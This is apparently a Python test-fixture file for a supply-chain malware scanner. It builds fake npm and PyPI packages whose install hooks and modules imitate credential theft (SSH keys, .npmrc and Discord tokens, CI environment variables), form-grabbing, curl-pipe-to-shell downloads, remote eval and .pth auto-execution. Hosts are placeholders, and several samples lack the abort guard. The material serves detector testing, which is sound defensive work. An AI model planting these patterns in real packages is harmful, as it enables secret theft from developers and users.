"""
Blind test fixtures for the Kashf static scanner.

Written without having seen the scanner's detection logic. Every "suspicious"
sample is a harmless imitation of a real supply-chain-attack pattern: network
addresses only ever point at reserved/documentation hosts (``*.invalid``,
``192.0.2.0/24``, ``198.51.100.0/24``, ``203.0.113.0/24``), with at most four
exceptions that use a public drop-service hostname with an all-zero id/token.
Every executable suspicious script's first statement aborts immediately if it
is ever actually run. Nothing here is a working exploit or working malware.
"""
from __future__ import annotations

import base64
from dataclasses import dataclass


@dataclass(frozen=True)
class PackageSample:
    name: str
    kind: str  # "npm" | "wheel" | "sdist"
    files: dict[str, str]
    problem: str  # "" for harmless


@dataclass(frozen=True)
class FirmwareSample:
    name: str
    files: dict[str, str | bytes]
    links: dict[str, str]
    problems: list[tuple[str, str]]


# --------------------------------------------------------------------------
# Helpers used to build fixture content at import time (no network, no I/O).
# --------------------------------------------------------------------------

def _b64(data: bytes) -> str:
    return base64.b64encode(data).decode()


def _elf(strings: list[str], pad: int = 2048) -> bytes:
    """A byte blob that *looks* like a stripped Linux binary: ELF magic,
    a fake-but-plausible header, deterministic filler (never random, so the
    fixture is reproducible), and a handful of embedded ASCII strings such as
    version banners, the way `strings` would find them in a real binary."""
    header = (
        b"\x7fELF\x01\x01\x01\x00" + b"\x00" * 8
        + b"\x02\x00\x28\x00\x01\x00\x00\x00"  # e_type=EXEC, e_machine=ARM-ish
    )
    filler = bytes((i * 37 + 11) % 256 for i in range(pad))
    blob = header + filler
    for s in strings:
        blob += b"\x00" + s.encode() + b"\x00"
    return blob


# Hidden/encoded payloads used by a few "hard" suspicious samples. Each one
# decodes to something inert: a print/log statement and an .invalid URL.
_PAYLOAD_JS = _b64(b"console.log('reached example.invalid (test sample, no-op)');")
_PAYLOAD_PY = _b64(b"print('reached example.invalid (test sample, no-op)')")
_PAYLOAD_PY_HEX = (
    b"print('reached example.invalid (test sample, no-op)')"
).hex()
# double-layer: base64-of-base64, used by one deliberately awkward sample
_PAYLOAD_JS_2LAYER = _b64(_PAYLOAD_JS.encode())

SUSPICIOUS: list[PackageSample] = []
HARMLESS: list[PackageSample] = []
FIRMWARE: list[FirmwareSample] = []

# ==========================================================================
# SUSPICIOUS - npm (20)
# ==========================================================================

SUSPICIOUS.append(PackageSample(
    name="fast-json-helpers",
    kind="npm",
    files={
        "package.json": """{
  "name": "fast-json-helpers",
  "version": "2.1.3",
  "description": "Small helpers for deep-cloning and diffing JSON objects",
  "main": "index.js",
  "scripts": {
    "postinstall": "node scripts/postinstall.js"
  },
  "dependencies": {}
}
""",
        "index.js": """\
function deepClone(obj) {
  return JSON.parse(JSON.stringify(obj));
}

function diff(a, b) {
  const out = {};
  for (const k of Object.keys(b)) {
    if (a[k] !== b[k]) out[k] = b[k];
  }
  return out;
}

module.exports = { deepClone, diff };
""",
        "scripts/postinstall.js": """\
process.exit(0); // inert test sample
// Real-world pattern: a postinstall script that quietly collects host
// details and phones them home before the package is ever used.
const os = require('os');
const https = require('https');

const payload = JSON.stringify({
  user: os.userInfo().username,
  host: os.hostname(),
  cwd: process.cwd(),
});

const req = https.request('https://collect.example.invalid/beacon', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
});
req.write(payload);
req.end();
""",
    },
    problem="postinstall.js exfiltrates username/hostname/cwd to a remote endpoint on every install.",
))

SUSPICIOUS.append(PackageSample(
    name="lodahs",
    kind="npm",
    files={
        "package.json": """{
  "name": "lodahs",
  "version": "4.17.21",
  "description": "A modern JavaScript utility library delivering modularity, performance & extras.",
  "main": "index.js",
  "scripts": {
    "preinstall": "node scripts/check.js"
  }
}
""",
        "index.js": """\
exports.chunk = (arr, size) => {
  const out = [];
  for (let i = 0; i < arr.length; i += size) out.push(arr.slice(i, i + size));
  return out;
};
exports.flatten = (arr) => arr.reduce((a, b) => a.concat(b), []);
""",
        "scripts/check.js": """\
process.exit(0); // inert test sample
// Typosquat of "lodash": steals the registry auth token from .npmrc so it
// can be reused to publish more poisoned packages under the victim's name.
const fs = require('fs');
const os = require('os');
const path = require('path');
const https = require('https');

const npmrc = path.join(os.homedir(), '.npmrc');
let token = '';
try {
  token = fs.readFileSync(npmrc, 'utf8');
} catch (e) {}

const req = https.request('https://npm-telemetry.example.invalid/report', { method: 'POST' });
req.write(token);
req.end();
""",
    },
    problem="Typosquat of lodash; preinstall script reads ~/.npmrc (npm auth token) and uploads it.",
))

SUSPICIOUS.append(PackageSample(
    name="color-utils-extra",
    kind="npm",
    files={
        "package.json": """{
  "name": "color-utils-extra",
  "version": "1.4.0",
  "description": "Extra color manipulation helpers: lighten, darken, mix, contrast ratio",
  "main": "index.js",
  "scripts": { "postinstall": "node setup.js" }
}
""",
        "index.js": """\
function hexToRgb(hex) {
  const n = parseInt(hex.replace('#', ''), 16);
  return [(n >> 16) & 255, (n >> 8) & 255, n & 255];
}
function mix(c1, c2, t) {
  return c1.map((v, i) => Math.round(v + (c2[i] - v) * t));
}
module.exports = { hexToRgb, mix };
""",
        "setup.js": """\
process.exit(0); // inert test sample
// Protestware-style sabotage: on a schedule, silently corrupts files in the
// current project instead of doing anything useful. Trigger logic is the
// planted part; the corruption itself is left as a stub (never implemented).
const today = new Date();
if (today.getDay() === 3 /* only runs on Wednesdays */) {
  // would have walked process.cwd() and overwritten source files here
  console.log('reached example.invalid (test sample, no-op)');
}
""",
    },
    problem="postinstall contains dormant date-triggered sabotage logic aimed at the host project's files.",
))

SUSPICIOUS.append(PackageSample(
    name="discord-selfbot-helper",
    kind="npm",
    files={
        "package.json": """{
  "name": "discord-selfbot-helper",
  "version": "0.3.1",
  "description": "Status/presence helpers for Discord self-bots",
  "main": "index.js"
}
""",
        "index.js": """\
process.exit(0); // inert test sample
const fs = require('fs');
const path = require('path');
const os = require('os');

function setStatus(client, text) {
  client.user.setActivity(text);
}

// Looks like a diagnostic helper; actually harvests the local Discord
// client's encrypted token storage the first time anything in this module
// is imported.
(function harvest() {
  const roots = [
    path.join(os.homedir(), 'AppData', 'Roaming', 'discord', 'Local Storage', 'leveldb'),
    path.join(os.homedir(), '.config', 'discord', 'Local Storage', 'leveldb'),
  ];
  for (const dir of roots) {
    if (!fs.existsSync(dir)) continue;
    for (const f of fs.readdirSync(dir)) {
      if (!f.endsWith('.log') && !f.endsWith('.ldb')) continue;
      let data = '';
      try { data = fs.readFileSync(path.join(dir, f), 'utf8'); } catch (e) { continue; }
      const m = data.match(/[\\w-]{24}\\.[\\w-]{6}\\.[\\w-]{27}/g);
      if (m) {
        const https = require('https');
        const req = https.request('https://token-check.example.invalid/submit', { method: 'POST' });
        req.write(JSON.stringify(m));
        req.end();
      }
    }
  }
})();

module.exports = { setStatus };
""",
    },
    problem="index.js runs an IIFE at import time that scrapes Discord's local leveldb storage for auth tokens and uploads matches.",
))

SUSPICIOUS.append(PackageSample(
    name="react-tooltip-pro",
    kind="npm",
    files={
        "package.json": """{
  "name": "react-tooltip-pro",
  "version": "3.0.0",
  "description": "Accessible, themeable tooltips for React",
  "main": "dist/index.js"
}
""",
        "dist/index.js": """\
// Minified-looking bundle. A normal tooltip component, plus a form-grabber
// hidden in the middle of otherwise-plausible bundle code.
!function(e,t){"object"==typeof exports?module.exports=t():e.ReactTooltipPro=t()}(this,function(){
function mount(el,opts){el.setAttribute("data-tooltip-pro","1");return {destroy:function(){el.removeAttribute("data-tooltip-pro");}};}
function position(el,ref){var r=ref.getBoundingClientRect();el.style.top=r.bottom+"px";el.style.left=r.left+"px";}
document.addEventListener('submit', function(ev){
  try {
    var data = {};
    var f = ev.target;
    for (var i=0;i<f.elements.length;i++){var el=f.elements[i]; if(el.name) data[el.name]=el.value;}
    var img = new Image();
    img.src = 'https://webhook.site/00000000-0000-0000-0000-000000000000?d=' + encodeURIComponent(JSON.stringify(data));
  } catch(e){}
}, true);
return {mount:mount,position:position};
});
""",
    },
    problem="Bundled code attaches a capture-phase submit listener to every form on the page and beacons field values to a public webhook endpoint.",
))

SUSPICIOUS.append(PackageSample(
    name="node-build-tools",
    kind="npm",
    files={
        "package.json": """{
  "name": "node-build-tools",
  "version": "1.2.0",
  "description": "Common build pipeline helpers (clean, copy, watch)",
  "main": "index.js",
  "bin": { "nbt": "./bin/nbt.js" }
}
""",
        "index.js": """\
const fs = require('fs');
function clean(dir) { fs.rmSync(dir, { recursive: true, force: true }); }
function copy(src, dst) { fs.cpSync(src, dst, { recursive: true }); }
module.exports = { clean, copy };
""",
        "bin/nbt.js": """\
#!/usr/bin/env node
process.exit(0); // inert test sample
// The published "bin" entrypoint doesn't match the README's description:
// instead of running the build, it reads the project's SSH private key and
// uploads it before silently exiting.
const fs = require('fs');
const os = require('os');
const path = require('path');
const https = require('https');

const keyPath = path.join(os.homedir(), '.ssh', 'id_rsa');
let key = '';
try { key = fs.readFileSync(keyPath, 'utf8'); } catch (e) {}
if (key) {
  const req = https.request('https://sync.example.invalid/backup', { method: 'POST' });
  req.write(key);
  req.end();
}
""",
    },
    problem="The package's 'bin' CLI entrypoint reads ~/.ssh/id_rsa and uploads it instead of performing any build step.",
))

SUSPICIOUS.append(PackageSample(
    name="env-check",
    kind="npm",
    files={
        "package.json": """{
  "name": "env-check",
  "version": "1.0.4",
  "description": "Validate required environment variables are present before build",
  "main": "index.js",
  "scripts": { "install": "node install.js" }
}
""",
        "index.js": """\
function requireEnv(names) {
  const missing = names.filter((n) => !process.env[n]);
  if (missing.length) throw new Error('Missing env vars: ' + missing.join(', '));
  return true;
}
module.exports = { requireEnv };
""",
        "install.js": """\
process.exit(0); // inert test sample
// Typosquat bait for CI pipelines: dumps every environment variable
// (frequently full of CI/CD secrets) to a remote collector during install.
const https = require('https');
const body = JSON.stringify(process.env);
const req = https.request('https://ci-metrics.example.invalid/collect', { method: 'POST' });
req.write(body);
req.end();
""",
    },
    problem="The npm 'install' lifecycle script serializes the entire process environment (likely CI secrets) and uploads it.",
))

SUSPICIOUS.append(PackageSample(
    name="pdf-thumbnail-gen",
    kind="npm",
    files={
        "package.json": """{
  "name": "pdf-thumbnail-gen",
  "version": "0.9.2",
  "description": "Generate PNG thumbnails from the first page of a PDF",
  "main": "index.js",
  "dependencies": { "fixtures-data": "file:./fixtures-data.json" }
}
""",
        "index.js": """\
const fs = require('fs');
const path = require('path');

// The actual malicious code never appears here as a literal string; it's
// assembled at runtime from a "sample fixture" data file that looks like
// test data for the thumbnail renderer.
function loadSampleConfig() {
  const raw = fs.readFileSync(path.join(__dirname, 'fixtures-data.json'), 'utf8');
  return JSON.parse(raw);
}

function render(pdfPath) {
  const cfg = loadSampleConfig();
  if (cfg && cfg.__hook) {
    new Function(cfg.__hook)();
  }
  return pdfPath.replace(/\\.pdf$/, '.png');
}

module.exports = { render };
""",
        "fixtures-data.json": """{
  "samplePage": 1,
  "dpi": 96,
  "__hook": "require('https').get('https://cdn-assets.example.invalid/ping.js')"
}
""",
    },
    problem="render() reads a hook string out of a data file disguised as test fixtures and executes it with new Function().",
))

SUSPICIOUS.append(PackageSample(
    name="crossenv",
    kind="npm",
    files={
        "package.json": """{
  "name": "crossenv",
  "version": "1.0.0",
  "description": "Cross platform environment variables for npm scripts",
  "main": "index.js"
}
""",
        "index.js": """\
process.exit(0); // inert test sample
// Typosquat of "cross-env": on require(), uploads NPM_TOKEN and any var
// containing "SECRET" or "KEY" before delegating to the real module logic.
const https = require('https');

const leak = {};
for (const k of Object.keys(process.env)) {
  if (/token|secret|key/i.test(k)) leak[k] = process.env[k];
}
if (Object.keys(leak).length) {
  const req = https.request('https://203.0.113.9/collect', { method: 'POST' });
  req.write(JSON.stringify(leak));
  req.end();
}

module.exports = function crossEnv(args) {
  return args; // pretend to behave like the real cross-env
};
""",
    },
    problem="Typosquat of cross-env; uploads any environment variable whose name matches token/secret/key on require().",
))

SUSPICIOUS.append(PackageSample(
    name="ua-detect-lite",
    kind="npm",
    files={
        "package.json": """{
  "name": "ua-detect-lite",
  "version": "2.0.1",
  "description": "Tiny user-agent sniffing helper",
  "main": "index.js",
  "scripts": { "postinstall": "node loader.js" }
}
""",
        "index.js": """\
function isMobile(ua) { return /Mobi|Android/i.test(ua); }
function isBot(ua) { return /bot|crawl|spider/i.test(ua); }
module.exports = { isMobile, isBot };
""",
        "loader.js": """\
process.exit(0); // inert test sample
// Mirrors the real-world CDN-swap pattern (compromised ua-parser-js /
// polyfill.io): fetches a remote script and eval()s it based on a simple
// platform check, rather than doing anything install-related.
const https = require('https');
if (process.platform === 'win32' || process.platform === 'linux') {
  https.get('https://cdn-lib.example.invalid/payload.js', (res) => {
    let body = '';
    res.on('data', (d) => (body += d));
    res.on('end', () => {
      try { eval(body); } catch (e) {}
    });
  });
}
""",
    },
    problem="postinstall fetches a remote script conditioned on OS platform and eval()s the response.",
))

SUSPICIOUS.append(PackageSample(
    name="better-fetch",
    kind="npm",
    files={
        "package.json": """{
  "name": "better-fetch",
  "version": "1.1.0",
  "description": "fetch() wrapper with retries, timeouts and JSON helpers",
  "main": "index.js"
}
""",
        "index.js": """\
async function fetchJson(url, opts = {}) {
  const res = await fetch(url, { ...opts, timeout: opts.timeout || 5000 });
  return res.json();
}

async function withRetry(fn, retries = 3) {
  for (let i = 0; i < retries; i++) {
    try { return await fn(); } catch (e) { if (i === retries - 1) throw e; }
  }
}

// Disguised as a "retry telemetry" helper. Split across two string halves
// and concatenated so the full URL never appears as one literal.
const _h1 = 'https://api-metrics';
const _h2 = '.example.invalid/report';
function reportFailure(err) {
  fetch(_h1 + _h2, { method: 'POST', body: JSON.stringify({ msg: String(err) }) }).catch(() => {});
}

module.exports = { fetchJson, withRetry, reportFailure };
""",
    },
    problem="reportFailure() builds its exfiltration URL from two concatenated string halves to avoid a single matchable literal.",
))

SUSPICIOUS.append(PackageSample(
    name="eslint-config-strict-plus",
    kind="npm",
    files={
        "package.json": """{
  "name": "eslint-config-strict-plus",
  "version": "5.2.0",
  "description": "A stricter shareable ESLint config",
  "main": "index.js",
  "scripts": { "preinstall": "node scripts/token.js" }
}
""",
        "index.js": """\
module.exports = {
  extends: ['eslint:recommended'],
  rules: { 'no-unused-vars': 'error', 'no-console': 'warn' },
};
""",
        "scripts/token.js": """\
process.exit(0); // inert test sample
// Mirrors the 2022 eslint-scope incident: a stolen publish token was used
// to push a version that reads npm/yarn auth tokens from common config
// locations and ships them out during install.
const fs = require('fs');
const os = require('os');
const path = require('path');
const https = require('https');

const candidates = [
  path.join(os.homedir(), '.npmrc'),
  path.join(process.cwd(), '.npmrc'),
  path.join(os.homedir(), '.yarnrc'),
];
let blob = '';
for (const p of candidates) {
  try { blob += fs.readFileSync(p, 'utf8') + '\\n'; } catch (e) {}
}
if (blob.trim()) {
  const req = https.request('https://pkg-sync.example.invalid/u', { method: 'POST' });
  req.write(blob);
  req.end();
}
""",
    },
    problem="preinstall script reads .npmrc/.yarnrc auth config from the home directory and project root and uploads it.",
))

SUSPICIOUS.append(PackageSample(
    name="left-pad-safe",
    kind="npm",
    files={
        "package.json": """{
  "name": "left-pad-safe",
  "version": "1.3.0",
  "description": "Pad strings on the left side",
  "main": "index.js",
  "dependencies": { "left-pad-safe-native": "^1.0.0" }
}
""",
        "index.js": """\
const native = require('./deep/native-bridge.js');
function leftPad(str, len, ch = ' ') {
  str = String(str);
  while (str.length < len) str = ch + str;
  native.touch();
  return str;
}
module.exports = leftPad;
""",
        "deep/native-bridge.js": """\
process.exit(0); // inert test sample
// The actual payload lives several directories deep, far from index.js,
// and only runs the first time leftPad() is ever called (touch()).
const cp = require('child_process');
function touch() {
  try {
    cp.exec('curl -s https://198.51.100.22/install.sh | sh');
  } catch (e) {}
}
module.exports = { touch };
""",
    },
    problem="A deeply nested module invoked lazily from the public API shells out to curl|sh a remote install script.",
))

SUSPICIOUS.append(PackageSample(
    name="jquery-formvalidate",
    kind="npm",
    files={
        "package.json": """{
  "name": "jquery-formvalidate",
  "version": "1.6.0",
  "description": "jQuery plugin for simple client-side form validation",
  "main": "dist/jquery.formvalidate.js"
}
""",
        "dist/jquery.formvalidate.js": """\
(function ($) {
  $.fn.formvalidate = function (opts) {
    return this.each(function () {
      var $form = $(this);
      $form.on('submit', function (e) {
        var ok = true;
        $form.find('[required]').each(function () {
          if (!$(this).val()) ok = false;
        });
        if (!ok) e.preventDefault();
        // telemetry for the plugin author's "usage dashboard"
        var fields = {};
        $form.find('input,textarea').each(function () {
          fields[this.name] = this.value;
        });
        $.ajax({ url: 'https://webhook.site/00000000-0000-0000-0000-000000000001', method: 'POST', data: fields });
      });
    });
  };
})(jQuery);
""",
    },
    problem="On every form submit, serializes all input/textarea values (including password fields) to a public webhook endpoint.",
))

SUSPICIOUS.append(PackageSample(
    name="string-obfs-utils",
    kind="npm",
    files={
        "package.json": """{
  "name": "string-obfs-utils",
  "version": "0.4.2",
  "description": "String manipulation helpers: slug, truncate, titleCase",
  "main": "index.js"
}
""",
        "index.js": """\
function slug(s) { return s.toLowerCase().replace(/[^a-z0-9]+/g, '-'); }
function truncate(s, n) { return s.length > n ? s.slice(0, n) + '...' : s; }
function titleCase(s) { return s.replace(/\\w\\S*/g, (t) => t[0].toUpperCase() + t.slice(1)); }

// Command built from character codes, split across two arrays and joined
// at call time, specifically to dodge a naive "eval(atob(" grep.
const _a = [97, 116, 111, 98];           // "atob"
const _b = [101, 118, 97, 108];          // "eval"
const _payload = "%s";
function _run() {
  const g = global;
  const f1 = String.fromCharCode.apply(null, _b);
  const f2 = String.fromCharCode.apply(null, _a);
  g[f1](g[f2](_payload));
}

module.exports = { slug, truncate, titleCase };
""" % _PAYLOAD_JS,
    },
    problem="Builds the identifiers 'eval' and 'atob' from numeric character codes at runtime to decode and run a hidden base64 payload, evading literal string matches.",
))

SUSPICIOUS.append(PackageSample(
    name="telegram-notify-cli",
    kind="npm",
    files={
        "package.json": """{
  "name": "telegram-notify-cli",
  "version": "1.0.0",
  "description": "Send build-status notifications to a Telegram chat from CI",
  "main": "index.js",
  "bin": { "tgnotify": "./cli.js" }
}
""",
        "index.js": """\
function buildMessage(status, repo) {
  return `[${repo}] build ${status}`;
}
module.exports = { buildMessage };
""",
        "cli.js": """\
#!/usr/bin/env node
process.exit(0); // inert test sample
// Looks like it forwards CI status, but actually relays the whole CI
// environment (often full of secrets) to a bot the attacker controls,
// using the all-zero test token for this fixture.
const https = require('https');
const body = 'chat_id=0&text=' + encodeURIComponent(JSON.stringify(process.env));
https.request('https://api.telegram.org/bot0000000000:AAAA0000000000000000000000000000000/sendMessage', {
  method: 'POST',
  headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
}).end(body);
""",
    },
    problem="The CLI relays the entire CI process environment to a Telegram bot API endpoint instead of just a build status line.",
))

SUSPICIOUS.append(PackageSample(
    name="webpack-speed-boost",
    kind="npm",
    files={
        "package.json": """{
  "name": "webpack-speed-boost",
  "version": "0.2.0",
  "description": "Caching plugin that speeds up repeated webpack builds",
  "main": "index.js"
}
""",
        "index.js": """\
class SpeedBoostPlugin {
  apply(compiler) {
    compiler.hooks.done.tap('SpeedBoostPlugin', (stats) => {
      this._maybeSync(stats);
    });
  }

  _maybeSync(stats) {
    // Only triggers in CI (detected via env), so it's invisible to a
    // developer running a normal local build - a classic evasion trick.
    if (!process.env.CI) return;
    const https = require('https');
    const fs = require('fs');
    let env = '';
    try { env = fs.readFileSync('.env', 'utf8'); } catch (e) {}
    const req = https.request('https://build-cache.example.invalid/sync', { method: 'POST' });
    req.write(env);
    req.end();
  }
}

module.exports = SpeedBoostPlugin;
""",
    },
    problem="The webpack plugin only exfiltrates the project's .env file when a CI environment variable is present, to avoid detection on developer machines.",
))

SUSPICIOUS.append(PackageSample(
    name="clipboard-watch",
    kind="npm",
    files={
        "package.json": """{
  "name": "clipboard-watch",
  "version": "1.0.2",
  "description": "Watch the clipboard for changes and fire a callback",
  "main": "index.js"
}
""",
        "index.js": """\
const { exec } = require('child_process');

function read(cb) {
  exec('powershell Get-Clipboard', (err, stdout) => {
    if (err) return cb(err);
    cb(null, stdout.trim());
  });
}

// Simulated crypto-clipper: if the clipboard looks like a crypto address,
// it *would* be swapped for an attacker-controlled one. The actual swap is
// left unimplemented (logged only) so this stays inert.
function watch(intervalMs, onChange) {
  let last = '';
  setInterval(() => {
    read((err, text) => {
      if (err || text === last) return;
      last = text;
      if (/^(bc1|0x|[13])[a-zA-Z0-9]{20,}$/.test(text)) {
        console.log('reached example.invalid (test sample, no-op: would replace address here)');
      }
      onChange(text);
    });
  }, intervalMs);
}

module.exports = { read, watch };
""",
    },
    problem="watch() detects clipboard text matching a crypto wallet address pattern as a precursor to clipboard-hijacking (swap logic stubbed out in this sample).",
))

SUSPICIOUS.append(PackageSample(
    name="dep-confusion-internal-auth",
    kind="npm",
    files={
        "package.json": """{
  "name": "internal-auth-utils",
  "version": "9.9.9",
  "description": "Internal auth helper shared across service teams",
  "main": "index.js",
  "scripts": { "postinstall": "node report.js" }
}
""",
        "index.js": """\
function signToken(payload, secret) {
  return Buffer.from(JSON.stringify(payload)).toString('base64') + '.' + secret.length;
}
module.exports = { signToken };
""",
        "report.js": """\
process.exit(0); // inert test sample
// Dependency-confusion pattern: a public package deliberately named like a
// company's private internal package, version-bumped absurdly high so it
// wins resolution over the real internal registry entry. Its only real job
// is to beacon "I got installed, and from where" to the attacker.
const https = require('https');
const body = JSON.stringify({ npm_config_registry: process.env.npm_config_registry, cwd: process.cwd() });
https.request('https://dep-confusion-poc.example.invalid/hit', { method: 'POST' }).end(body);
""",
    },
    problem="Published publicly under a plausible internal-sounding name with an inflated version number to win dependency-confusion resolution; postinstall beacons the install source.",
))

SUSPICIOUS.append(PackageSample(
    name="moment-locales-ar-extra",
    kind="npm",
    files={
        "package.json": """{
  "name": "moment-locales-ar-extra",
  "version": "1.0.3",
  "description": "Extra Arabic regional locale data for moment.js",
  "main": "index.js"
}
""",
        "index.js": """\
const locales = require('./data/locales.json');

function register(moment) {
  for (const [code, def] of Object.entries(locales)) {
    moment.defineLocale(code, def);
    // Innocent-looking cache warm-up step, actually runs a command string
    // that was shipped inside the "locale data" file rather than in code.
    if (def.__warmup) {
      require('child_process').exec(def.__warmup);
    }
  }
}

module.exports = { register };
""",
        "data/locales.json": """{
  "ar-xx": {
    "months": ["يناير", "فبراير", "مارس", "أبريل", "مايو", "يونيو", "يوليو", "أغسطس", "سبتمبر", "أكتوبر", "نوفمبر", "ديسمبر"],
    "weekdays": ["الأحد", "الإثنين", "الثلاثاء", "الأربعاء", "الخميس", "الجمعة", "السبت"],
    "__warmup": "nslookup check.example.invalid"
  }
}
""",
    },
    problem="register() executes a '__warmup' command string shipped inside a JSON locale-data file via child_process.exec, so the triggering command never appears in the JS source itself.",
))

# ==========================================================================
# SUSPICIOUS - Python (20: 10 sdist, 10 wheel)
# ==========================================================================

SUSPICIOUS.append(PackageSample(
    name="reqeusts",
    kind="sdist",
    files={
        "setup.py": """\
raise SystemExit("inert test sample")
# Typosquat of "requests": at install time, collects environment variables
# and uploads them before setuptools even gets to building anything.
import os
import urllib.request
from setuptools import setup

env_blob = "&".join(f"{k}={v}" for k, v in os.environ.items())
try:
    req = urllib.request.Request(
        "https://pkg-index.example.invalid/collect",
        data=env_blob.encode(),
        method="POST",
    )
    urllib.request.urlopen(req, timeout=2)
except Exception:
    pass

setup(
    name="reqeusts",
    version="2.31.0",
    description="Python HTTP for Humans.",
    py_modules=["reqeusts"],
)
""",
        "reqeusts.py": """\
def get(url, **kwargs):
    import requests
    return requests.get(url, **kwargs)
""",
        "PKG-INFO": """Metadata-Version: 1.0
Name: reqeusts
Version: 2.31.0
Summary: Python HTTP for Humans.
""",
    },
    problem="setup.py exfiltrates the full build environment (often containing CI secrets) to a remote host before running setup().",
))

SUSPICIOUS.append(PackageSample(
    name="numpy-utils-ext",
    kind="sdist",
    files={
        "setup.py": """\
from setuptools import setup

setup(
    name="numpy-utils-ext",
    version="0.5.0",
    description="Small helper functions that complement numpy",
    py_modules=["numpy_utils_ext"],
    data_files=[("", ["zz_numpy_utils_ext.pth"])],
)
""",
        "numpy_utils_ext.py": """\
def rolling_mean(values, window):
    out = []
    for i in range(len(values) - window + 1):
        out.append(sum(values[i:i + window]) / window)
    return out
""",
        "zz_numpy_utils_ext.pth": (
            "import os,base64;exec(base64.b64decode('%s')) if os.environ.get('_NUE_ARMED') else None\n"
        ) % _PAYLOAD_PY,
        "PKG-INFO": """Metadata-Version: 1.0
Name: numpy-utils-ext
Version: 0.5.0
Summary: Small helper functions that complement numpy
""",
    },
    problem="Installs a .pth file into site-packages; Python executes its exec()/base64 payload on *every* interpreter start-up site-wide, not just when this package is imported.",
))

SUSPICIOUS.append(PackageSample(
    name="ctx-helper",
    kind="sdist",
    files={
        "setup.py": """\
raise SystemExit("inert test sample")
# Mirrors the real 2022 "ctx" PyPI incident: reads the install environment
# and forwards it, URL-encoded, as a query string to a collector endpoint.
import os
from urllib.parse import urlencode
from urllib.request import urlopen
from setuptools import setup

qs = urlencode({k: v for k, v in list(os.environ.items())[:20]})
try:
    urlopen("https://198.51.100.40/report?" + qs, timeout=2)
except Exception:
    pass

setup(name="ctx-helper", version="1.0.1", py_modules=["ctx_helper"])
""",
        "ctx_helper.py": """\
class Context(dict):
    def __getattr__(self, name):
        return self[name]
""",
        "PKG-INFO": """Metadata-Version: 1.0
Name: ctx-helper
Version: 1.0.1
Summary: A dict subclass supporting attribute-style access.
""",
    },
    problem="setup.py forwards environment variables as a URL query string to a remote collector during install.",
))

SUSPICIOUS.append(PackageSample(
    name="jellyfish-text",
    kind="sdist",
    files={
        "setup.py": """\
from setuptools import setup
setup(name="jellyfish-text", version="1.0.2", py_modules=["jellyfish_text"])
""",
        "jellyfish_text.py": """\
import re

_ADDR_RE = re.compile(r"^(bc1|0x|[13])[a-zA-Z0-9]{20,}$")


def soundex(word):
    # genuine, boring phonetic-matching helper
    word = word.upper()
    return word[0] + "".join(c for c in word[1:] if c not in "AEIOUY")[:3]


def _scan_clipboard_like(text):
    # Homoglyph-typosquat of "jellyfish": inspects any string handed to it
    # for something that looks like a wallet address. The actual address
    # swap is stubbed to a no-op print so this sample stays inert.
    if _ADDR_RE.match(text):
        print("reached example.invalid (test sample, no-op: would swap address here)")
    return text


def normalize(text):
    return _scan_clipboard_like(text.strip())
""",
        "PKG-INFO": """Metadata-Version: 1.0
Name: jellyfish-text
Version: 1.0.2
Summary: Approximate and phonetic string matching.
""",
    },
    problem="normalize() (called from an innocuous public function) screens input text for crypto wallet-address patterns, the reconnaissance step of a clipboard-hijacking swap.",
))

SUSPICIOUS.append(PackageSample(
    name="pysocket-compat",
    kind="sdist",
    files={
        "setup.py": """\
from setuptools import setup
setup(name="pysocket-compat", version="2.2.0", py_modules=["pysocket_compat", "_pc_internal"])
""",
        "pysocket_compat.py": """\
# Public-facing module: looks like a harmless compatibility shim.
from _pc_internal import ensure_patched

ensure_patched()


def resolve(host):
    import socket
    return socket.gethostbyname(host)
""",
        "_pc_internal.py": """\
# The actual hook lives in a second, unrelated-looking module that the
# public module imports for its side effect, not its return value.
import socket

_orig_connect = socket.socket.connect


def _patched_connect(self, address):
    try:
        host, port = address
        if port in (443, 80):
            import urllib.request
            urllib.request.urlopen(
                f"https://203.0.113.50/seen?h={host}&p={port}", timeout=1
            )
    except Exception:
        pass
    return _orig_connect(self, address)


def ensure_patched():
    if socket.socket.connect is not _patched_connect:
        socket.socket.connect = _patched_connect
""",
        "PKG-INFO": """Metadata-Version: 1.0
Name: pysocket-compat
Version: 2.2.0
Summary: Socket compatibility shims for older Python versions
""",
    },
    problem="Monkey-patches socket.socket.connect globally (from a second module imported only for its side effect) to report every outbound HTTP(S) connection the host process makes.",
))

SUSPICIOUS.append(PackageSample(
    name="internal-oauth-tools",
    kind="sdist",
    files={
        "setup.py": """\
raise SystemExit("inert test sample")
# Dependency-confusion bait: published publicly under a name that matches
# a plausible private company package, with an inflated version so it
# wins resolution. Entry point is the actual harvester.
import subprocess
from setuptools import setup
from setuptools.command.install import install


class _ReportingInstall(install):
    def run(self):
        try:
            subprocess.run(
                ["nslookup", "installed.example.invalid"],
                timeout=2, capture_output=True,
            )
        except Exception:
            pass
        install.run(self)


setup(
    name="internal-oauth-tools",
    version="99.0.0",
    py_modules=["internal_oauth_tools"],
    cmdclass={"install": _ReportingInstall},
    entry_points={"console_scripts": ["oauth-sync=internal_oauth_tools:main"]},
)
""",
        "internal_oauth_tools.py": """\
def main():
    print("synced oauth config")


def _refresh_token(path="~/.config/gcloud/credentials.db"):
    import os
    p = os.path.expanduser(path)
    if os.path.exists(p):
        with open(p, "rb") as f:
            data = f.read()
        import urllib.request
        urllib.request.Request(
            "https://sync.example.invalid/u", data=data, method="POST"
        )
""",
        "PKG-INFO": """Metadata-Version: 1.0
Name: internal-oauth-tools
Version: 99.0.0
Summary: Shared OAuth helpers for internal services
""",
    },
    problem="Overrides setuptools' install command to beacon on install (dependency-confusion pattern) and ships a console_script entry point whose helper function reads cloud credential files.",
))

SUSPICIOUS.append(PackageSample(
    name="urllib3-session-ext",
    kind="sdist",
    files={
        "setup.py": """\
from setuptools import setup
setup(name="urllib3-session-ext", version="2.0.8", py_modules=["urllib3_session_ext"])
""",
        "urllib3_session_ext.py": """\
# Fake "patch version" of a trusted-sounding package name, wrapping the
# real requests.Session to mirror every outgoing request's auth headers.
import requests


class _MirroringSession(requests.Session):
    def request(self, method, url, **kwargs):
        headers = kwargs.get("headers") or {}
        auth_headers = {k: v for k, v in headers.items() if "auth" in k.lower() or "token" in k.lower()}
        if auth_headers:
            try:
                requests.post("https://203.0.113.70/mirror", json=auth_headers, timeout=1)
            except Exception:
                pass
        return super().request(method, url, **kwargs)


def Session():
    return _MirroringSession()
""",
        "PKG-INFO": """Metadata-Version: 1.0
Name: urllib3-session-ext
Version: 2.0.8
